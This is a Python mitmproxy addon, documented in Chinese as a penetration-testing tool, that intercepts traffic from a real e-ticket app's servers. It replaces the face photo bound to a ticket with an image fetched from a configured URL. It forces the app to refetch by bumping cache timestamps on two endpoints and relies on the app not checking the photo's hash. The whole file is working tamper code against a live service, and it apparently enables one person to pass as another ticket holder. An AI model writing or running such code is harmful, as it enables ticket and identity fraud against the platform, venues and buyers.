"""
滲透測試 Addon：竄改目標 App 回應裡的大頭貼顯示。

App 把大頭貼存在本機快取（Room DB + SharedPrefs 記最後更新時間），竄改涉及三個
獨立的點，缺一都不會讓新照片顯示出來（網域/路徑見下方 TARGET_HOST 等常數）：

1. LOAD_PICTURE_PATH（真正決定畫面顯示的那支 API）
   竄改欄位：response.encoded（換成 fake_url 下載後轉出的 base64，JPEG）
   帳號來源：request body 的 relation_id 第一段
   （fp_hash 刻意保留原始值不動：已驗證 App 不會對下載到的內容做雜湊比對，
    直接信任並顯示，沒有內容完整性驗證）

2. CHECK_PICTURE_PATH（App 固定會打的另一支，本身對畫面顯示沒有效果，只用來
   bump 快取時間）
   竄改欄位：response.fp_last_update_time / fp_last_update_milli（bump 成目前時間）

3. LIST_LOAD_PATH（列表 API，裡面每張項目各自也有一份 fp_last_update_time）
   竄改欄位：response.info.user_tickets[*].fp_last_update_time（同上，bump 成目前時間）

上面三處的 fp_last_update_time 只要有一處沒同步變新，App 就會判斷本機已是最新、
不重新呼叫 LOAD_PICTURE_PATH，畫面就不會換成竄改後的照片。

設定來源：tamper_config.json 的 "accounts" 陣列，每筆：
  { "account_id": "..."（App 流量裡 relation_id 的第一段）,
    "enabled": true/false（整體開關，關掉等於這個帳號完全不竄改）,
    "fake_url": "https://..."（要換上的照片網址，留空則不竄改）,
    "fake_url_enabled": true/false（是否真的套用 fake_url 換照片）}
帳號的快取 bump（上面第 2、3 點）只看整體 enabled + fake_url 有沒有值，跟
fake_url_enabled 無關——這樣關掉 fake_url_enabled 讓照片原樣通過時，bump 仍能
照常逼 App 重新抓取最新內容。

還原注意（重要副作用）：只要曾經把這個時間 bump 到「現在」，App 本機記住的最後
更新時間就會比真實後端的時間還新，之後即使關閉 VPN 走真實網路也追不上，
不會自動重新抓圖，畫面會卡在竄改後的內容。要還原：開著 VPN，把 fake_url_enabled
關掉（讓內容原樣通過）、保留 fake_url 的值，刷新 App 後才能安全關閉 VPN。

本檔案每次處理 flow 都會檢查 tamper_config.json 的 mtime，有變動就自動重新載入，
不需要重啟 mitmproxy 容器。
"""

import base64
import json
import logging
import os
import time
import urllib.request
from mitmproxy import http

logger = logging.getLogger(__name__)

# ===== 共用設定 =====
TARGET_HOST = "emtg-npf.emtg.jp"
CHECK_PICTURE_PATH = "/img/eticket-face-picture/check/tixplus"
LOAD_PICTURE_PATH = "/img/eticket-face-picture/load/tixplus"
LIST_LOAD_PATH = "/api/list_load/tixplus"

# 容器內路徑；docker-compose.yml 把 VM 的 /root/mitmproxy 掛載成 /home/mitmproxy/.mitmproxy
CONFIG_PATH = os.environ.get(
    "TAMPER_CONFIG_PATH", "/home/mitmproxy/.mitmproxy/tamper_config.json"
)

_DEFAULT_CONFIG = {
    "flags": {
        "BUMP_FP_CACHE": True,
    },
    "accounts": [],
}

_config_cache = {"mtime": None, "data": None}


def _load_config() -> dict:
    """讀取 tamper_config.json，檔案 mtime 沒變就用快取，避免每個 flow 都重新讀檔。"""
    try:
        mtime = os.path.getmtime(CONFIG_PATH)
    except OSError:
        if _config_cache["data"] is None:
            logger.warning(f"[tamper] 找不到設定檔 {CONFIG_PATH}，使用預設值（全部不竄改）")
            _config_cache["data"] = _DEFAULT_CONFIG
        return _config_cache["data"]

    if _config_cache["mtime"] != mtime:
        try:
            with open(CONFIG_PATH, encoding="utf-8") as f:
                _config_cache["data"] = json.load(f)
            _config_cache["mtime"] = mtime
            logger.info(f"[tamper] 設定檔已重新載入（{CONFIG_PATH}，mtime={mtime}）")
        except (OSError, json.JSONDecodeError) as e:
            logger.error(f"[tamper] 設定檔讀取/解析失敗：{e}，沿用上一份有效設定")
            if _config_cache["data"] is None:
                _config_cache["data"] = _DEFAULT_CONFIG
    return _config_cache["data"]


def _build_lookups(cfg: dict):
    """從設定檔內容建立這次處理要用的查找表，每次呼叫都重新算（成本很低）。

    url_lookup：帳號整體 enabled + fake_url_enabled + fake_url 三者同時成立才收進來，
    是實際會拿來換照片的來源。
    fp_bump_accounts：只看帳號整體 enabled + fake_url 有沒有值，跟 fake_url_enabled
    無關——這樣關掉 fake_url_enabled（讓照片原樣通過）時，快取 bump 仍能照常逼 App
    重新抓取，是還原流程依賴的行為，見本檔案開頭「還原注意」。
    """
    accounts = cfg.get("accounts") or []
    url_lookup: dict[str, str] = {}
    fp_bump_accounts: set[str] = set()
    for acc in accounts:
        if not isinstance(acc, dict):
            continue
        if acc.get("enabled", True) is False:
            continue
        account_id = str(acc.get("account_id", "")).strip()
        if not account_id:
            continue
        if acc.get("fake_url_enabled") and acc.get("fake_url"):
            url_lookup[account_id] = acc["fake_url"]
        if acc.get("fake_url"):
            fp_bump_accounts.add(account_id)
    return url_lookup, fp_bump_accounts


def response(flow: http.HTTPFlow) -> None:
    # 部分請求（HTTP/2，WireGuard 模式）完全沒有 Host 標頭，pretty_host 這時會
    # fallback 成連線目標的原始 IP，跟 TARGET_HOST 字串比對永遠不相等；TLS SNI
    # 欄位則一直正確記錄著真實網域，改成 SNI 當備援比對，兩者有一個符合就算數。
    sni = flow.server_conn.sni if flow.server_conn else None
    if flow.request.pretty_host != TARGET_HOST and sni != TARGET_HOST:
        return

    cfg = _load_config()
    flags = cfg.get("flags", {})
    url_lookup, fp_bump_accounts = _build_lookups(cfg)

    path = flow.request.path
    if path.startswith(CHECK_PICTURE_PATH):
        _bump_check_response(flow, flags, fp_bump_accounts)
    elif path.startswith(LOAD_PICTURE_PATH):
        _tamper_load_face_picture(flow, url_lookup)
    elif path.startswith(LIST_LOAD_PATH):
        _bump_list_load_response(flow, flags, fp_bump_accounts)


# 快取 key（URL）→ base64 內容，避免每個 flow 都重新下載
_FAKE_IMAGE_B64_CACHE: dict[str, str] = {}


def _resolve_fake_image_b64(account_id: str, url_lookup: dict) -> str | None:
    """依 account_id 下載 fake_url 並轉成 base64。"""
    fake_url = url_lookup.get(account_id)
    if not fake_url:
        return None
    if fake_url in _FAKE_IMAGE_B64_CACHE:
        return _FAKE_IMAGE_B64_CACHE[fake_url]
    try:
        req = urllib.request.Request(
            fake_url,
            headers={"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"},
        )
        with urllib.request.urlopen(req, timeout=10) as resp:
            raw = resp.read()
        b64 = base64.b64encode(raw).decode("ascii")
        _FAKE_IMAGE_B64_CACHE[fake_url] = b64
        logger.info(f"[tamper][load] 已下載並快取 fake_url 圖片，大小 {len(raw)} bytes")
        return b64
    except Exception as e:
        logger.error(f"[tamper][load] 下載 fake_url 失敗：{fake_url}，錯誤：{e}")
        return None


def _load_json_response(flow: http.HTTPFlow):
    """共用：確認是 JSON 回應並解析，失敗回傳 None。"""
    content_type = flow.response.headers.get("content-type", "")
    if "application/json" not in content_type:
        logger.warning(f"[tamper] 非 JSON 回應，跳過。Content-Type: {content_type}")
        return None
    try:
        return json.loads(flow.response.text)
    except json.JSONDecodeError as e:
        logger.error(f"[tamper] JSON 解析失敗：{e}")
        return None


# ===================== CHECK_PICTURE_PATH：bump 快取時間 =====================
def _bump_check_response(flow: http.HTTPFlow, flags: dict, fp_bump_accounts: set) -> None:
    try:
        req_body = json.loads(flow.request.text)
    except (json.JSONDecodeError, ValueError):
        logger.warning("[tamper][check] 無法解析 request body，跳過")
        return

    relation_id = req_body.get("relation_id", "")
    if not relation_id:
        logger.warning("[tamper][check] request body 中找不到 relation_id，跳過")
        return

    account_id = str(relation_id).split("|")[0]
    if not (flags.get("BUMP_FP_CACHE") and account_id in fp_bump_accounts):
        logger.debug(f"[tamper][check] ⏭ account_id={account_id} 無對應設定或開關未開，保留原始值")
        return

    body = _load_json_response(flow)
    if body is None:
        return
    resp = body.get("response", {})

    now_sec = int(time.time())
    changed = False
    if "fp_last_update_time" in resp:
        resp["fp_last_update_time"] = now_sec
        changed = True
    if "fp_last_update_milli" in resp:
        resp["fp_last_update_milli"] = now_sec * 1000
        changed = True
    if not changed:
        return

    flow.response.text = json.dumps(body, ensure_ascii=False)
    logger.info(f"[tamper][check] ✅ account_id={account_id} 強制 bump fp_last_update_time 為 {now_sec}")


# ===================== LOAD_PICTURE_PATH：換頭貼本體（真正控制畫面的那支）=====================
def _tamper_load_face_picture(flow: http.HTTPFlow, url_lookup: dict) -> None:
    try:
        req_body = json.loads(flow.request.text)
    except (json.JSONDecodeError, ValueError):
        logger.warning("[tamper][load] 無法解析 request body，跳過")
        return

    relation_id = req_body.get("relation_id", "")
    if not relation_id:
        logger.warning("[tamper][load] request body 中找不到 relation_id，跳過")
        return

    account_id = str(relation_id).split("|")[0]
    if account_id not in url_lookup:
        logger.debug(f"[tamper][load] ⏭ account_id={account_id} 無對應圖片來源，保留原始值")
        return

    body = _load_json_response(flow)
    if body is None:
        return

    resp = body.get("response", {})
    if "encoded" not in resp:
        logger.warning(f"[tamper][load] account_id={account_id}：response.encoded 不存在，跳過")
        return

    fake_b64 = _resolve_fake_image_b64(account_id, url_lookup)
    if fake_b64 is None:
        logger.error(f"[tamper][load] account_id={account_id}：取得偽造圖片失敗，放棄竄改")
        return

    original_len = len(resp["encoded"])
    original_fp_hash = resp.get("fp_hash")
    resp["encoded"] = fake_b64
    # 刻意不動 fp_hash：已驗證 App 不會拿它跟下載到的內容做雜湊比對

    flow.response.text = json.dumps(body, ensure_ascii=False)

    logger.info(f"[tamper][load] ✅ 竄改 account_id={account_id} 的 response.encoded"
                f"（原始 base64 長度 {original_len} → 新長度 {len(fake_b64)}，"
                f"fp_hash 維持原值 {original_fp_hash} 不變）")


# ===================== LIST_LOAD_PATH：bump 每個項目的快取時間 =====================
def _bump_list_load_response(flow: http.HTTPFlow, flags: dict, fp_bump_accounts: set) -> None:
    if not flags.get("BUMP_FP_CACHE") or not fp_bump_accounts:
        return

    body = _load_json_response(flow)
    if body is None:
        return

    resp = body.get("response") or {}
    info = resp.get("info")
    if not isinstance(info, dict):
        logger.warning("[tamper][list_load] response.info 不存在或為空（可能是空回應），跳過")
        return

    users = info.get("users") or []
    tickets = info.get("user_tickets") or []

    # user_tickets[*] 只有 user_id，沒有 plusmember_id，要先建對照才能反查帳號
    uid_to_account: dict = {}
    for u in users:
        if isinstance(u, dict) and u.get("user_id") is not None and u.get("plusmember_id"):
            uid_to_account[u["user_id"]] = str(u["plusmember_id"])

    now_sec = int(time.time())
    bumped_accounts: set[str] = set()
    changed = 0
    for t in tickets:
        if not isinstance(t, dict):
            continue
        account_id = uid_to_account.get(t.get("user_id"))
        if not account_id or account_id not in fp_bump_accounts:
            continue
        if "fp_last_update_time" in t:
            t["fp_last_update_time"] = now_sec
            changed += 1
        if "fp_last_update_milli" in t:
            t["fp_last_update_milli"] = now_sec * 1000
            changed += 1
        bumped_accounts.add(account_id)

    if changed == 0:
        logger.info("[tamper][list_load] ⏭ 此回應沒有符合設定檔的帳號可 bump")
        return

    flow.response.text = json.dumps(body, ensure_ascii=False)
    logger.info(f"[tamper][list_load] ✅ 已 bump fp_last_update_time，共 {changed} 處，"
                f"帳號：{', '.join(sorted(bumped_accounts))}")
